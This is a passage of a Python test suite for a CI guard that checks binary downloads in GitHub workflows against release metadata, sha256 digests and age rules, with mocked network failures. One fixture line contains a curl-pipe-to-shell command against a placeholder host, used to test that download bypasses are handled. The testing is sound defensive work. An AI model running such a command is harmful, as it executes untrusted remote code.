      text = (root / wf).read_text(encoding="utf-8")
      used = [seg for _, line in (x for st in module._steps(text) for x in st) for seg in module._fetch_segments(line) if re.fullmatch(rx, seg.strip())]
      self.assertTrue(used, f"allowlist entry matches nothing in {wf}: {rx}")

  def test_current_workflows_pass_the_download_guard(self):
    root = Path(__file__).resolve().parents[3]
    texts = {
      p.relative_to(root).as_posix(): p.read_text(encoding="utf-8")
      for d in (root / module.WORKFLOW_DIR, root / module.ACTIONS_DIR) if d.is_dir()
      for p in sorted(d.rglob("*.y*ml"))
    }
    self.assertEqual(len(module.parse_ci_binaries(texts)), len(module.CI_BINARIES))

  def test_base_mode_ignores_download_bypasses(self):
    # D-BINARY-BASE: the base tree is parsed non-strict, so an old bypass never blocks a repairing PR
    self.assertEqual(len(module.parse_ci_binaries(workflow_texts(extra="      - run: curl https://e.example/i | sh\n"), strict=False)), 5)

  def test_collect_entries_scans_actions_dir_recursively(self):
    with tempfile.TemporaryDirectory() as tmp:
      root = Path(tmp)
      write_workflows(root, "v0.11.0")
      (root / module.NPM_LOCKFILE).parent.mkdir(parents=True)
      (root / module.PIP_REQUIREMENTS).parent.mkdir(parents=True)
      (root / module.NPM_LOCKFILE).write_text("{}", encoding="utf-8")
      (root / module.PIP_REQUIREMENTS).write_text("", encoding="utf-8")
      for cmd in (["init", "-q"], ["config", "user.email", "t@example.com"], ["config", "user.name", "T"], ["add", "."], ["commit", "-q", "-m", "base"]):
        subprocess.run(["git", "-C", str(root), *cmd], check=True)
      nested = root / ".github/actions/a/b/action.yml"
      nested.parent.mkdir(parents=True)
      nested.write_text(f"      - run: echo {'d' * 64} | sha256sum -c -\n", encoding="utf-8")
      with self.assertRaises(ValueError):
        module.collect_entries(root, "HEAD")

  def test_prerelease_is_a_violation(self):
    rel = {"tag_name": "v0.12.0", "published_at": "2026-11-01T00:00:00Z", "prerelease": True}
    with self.assertRaises(KeyError):
      module.lookup_release_time("github-release", "koalaman/shellcheck", "v0.12.0", None, {("github-release", "koalaman/shellcheck@v0.12.0"): rel})

  def test_github_http_path_fails_closed(self):
    base = module.parse_ci_binaries(workflow_texts("v0.11.0"))
    cur = module.parse_ci_binaries(workflow_texts("v0.12.0"))
    now = datetime(2026, 12, 10, tzinfo=timezone.utc)
    release = {
      "tag_name": "v0.12.0", "published_at": "2026-11-01T00:00:00Z",
      "assets": [{"name": "shellcheck-v0.12.0.linux.x86_64.tar.xz", "digest": "sha256:" + "a" * 64}],
    }

    class Resp:
      def __init__(self, body):
        self.body = body

      def __enter__(self):
        return self

      def __exit__(self, *exc):
        return False

      def read(self):
        return self.body

    def raising(exc):
      def fake(*args, **kwargs):
        raise exc
      return fake

    original = module.urllib.request.urlopen
    try:
      cases = {
        "403": raising(urllib.error.HTTPError("u", 403, "rate limit", {}, None)),
        "404": raising(urllib.error.HTTPError("u", 404, "not found", {}, None)),
        "timeout": raising(socket.timeout("timed out")),
        "remote disconnected": raising(http.client.RemoteDisconnected("closed")),
        "oserror": raising(OSError("network down")),
        "list body": lambda *a, **k: Resp(b"[]"),
        "tag_name mismatch": lambda *a, **k: Resp(json.dumps({**release, "tag_name": "v9.9.9"}).encode()),
        "prerelease": lambda *a, **k: Resp(json.dumps({**release, "prerelease": True}).encode()),
        "draft": lambda *a, **k: Resp(json.dumps({**release, "draft": True}).encode()),
      }
      for label, fake in cases.items():
        module.urllib.request.urlopen = fake
        with self.subTest(label=label):
          violations, checked = module.evaluate_delta(base, cur, now=now)
          self.assertEqual(checked, 1)
          self.assertGreaterEqual(len(violations), 1)
      module.urllib.request.urlopen = lambda *a, **k: Resp(json.dumps(release).encode())
      self.assertEqual(module.evaluate_delta(base, cur, now=now), ([], 1))
      module.urllib.request.urlopen = lambda *a, **k: Resp(json.dumps({**release, "assets": [{"name": "shellcheck-v0.12.0.linux.x86_64.tar.xz"}]}).encode())
      violations, _ = module.evaluate_delta(base, cur, now=now)
      self.assertEqual(len(violations), 1)
      self.assertIn("no sha256 digest published", violations[0])
    finally:
      module.urllib.request.urlopen = original

  def test_cli_binary_bump_end_to_end(self):
    with tempfile.TemporaryDirectory() as tmp:
      root = Path(tmp)
      write_workflows(root, "v0.11.0")
      npm_file = root / module.NPM_LOCKFILE
      pip_file = root / module.PIP_REQUIREMENTS
      npm_file.parent.mkdir(parents=True)
      pip_file.parent.mkdir(parents=True)
      npm_file.write_text(json.dumps({"packages": {"node_modules/tool": {"version": "1.0.0"}}}), encoding="utf-8")
      pip_file.write_text("jsonschema==4.25.0 --hash=sha256:" + "a" * 64 + "\n", encoding="utf-8")
      for cmd in (["init", "-q"], ["config", "user.email", "t@example.com"], ["config", "user.name", "T"], ["add", "."], ["commit", "-q", "-m", "base"]):
        subprocess.run(["git", "-C", str(root), *cmd], check=True)
      write_workflows(root, "v0.12.0")
      meta = root / "meta.json"
      args = [sys.executable, str(SCRIPT), "--root", str(root), "--base", "HEAD", "--metadata-json", str(meta), "--now", "2026-12-10T00:00:00Z"]
      meta.write_text(json.dumps(digest_meta(age="2026-12-05T00:00:00Z")), encoding="utf-8")
      cp = subprocess.run(args, capture_output=True, text=True, check=False)
      self.assertEqual(cp.returncode, 1)
      self.assertIn("github-release:koalaman/shellcheck@v0.12.0", cp.stderr)
      meta.write_text(json.dumps(digest_meta()), encoding="utf-8")
      cp = subprocess.run(args, capture_output=True, text=True, check=False)
      self.assertEqual(cp.returncode, 0, cp.stderr)
      # moving the version to another variable name must fail the whole gate
      lint = root / ".github/workflows/lint.yml"
      lint.write_text(lint.read_text().replace("SHELLCHECK_VERSION", "SC_VER"), encoding="utf-8")
      cp = subprocess.run(args, capture_output=True, text=True, check=False)
      self.assertEqual(cp.returncode, 1)
      self.assertIn("SHELLCHECK_VERSION", cp.stderr)
